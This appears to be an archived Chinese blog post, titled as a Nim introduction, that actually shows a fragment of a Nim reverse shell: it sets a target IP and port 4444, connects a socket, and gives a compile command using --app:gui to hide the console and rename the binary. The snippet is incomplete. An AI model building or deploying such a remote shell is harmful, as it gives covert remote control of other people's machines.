---
title: Nim入门
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/01/13/Nim%E5%85%A5%E9%97%A8
published_at: '2024-01-13'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 编程语言
summary: Nim入门配置按照实际情况配置IP及端口，保存文件为nimshell.nim。 123456789var targetIP="192.168.1.25" targetPort="4444"let exitMessage="Exiting.."
  changeDirectoryCommand="cd"
license: 版权归原作者所有
content_hash: sha256:b8f4d30cc65aff3ff3a2f49abe0dfc1f9af3c3469f8872d52e6ef39f0a662178
---

> **原文标题**：Nim入门
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/01/13/Nim%E5%85%A5%E9%97%A8>
> **发布日期**：2024-01-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 配置

按照实际情况配置IP及端口，保存文件为nimshell.nim。

```
var
    targetIP="192.168.1.25"
    targetPort="4444"
let
    exitMessage="Exiting.."
    changeDirectoryCommand="cd"
    defaultDirectory="C:\\"
try:
    socket.connect(targetIP,Port(parseInt(targetPort)))
```

## 编译

```bash
nim c -d:mingw --app:gui nimshell.nim && mv nimshell.exe myshell.exe
```
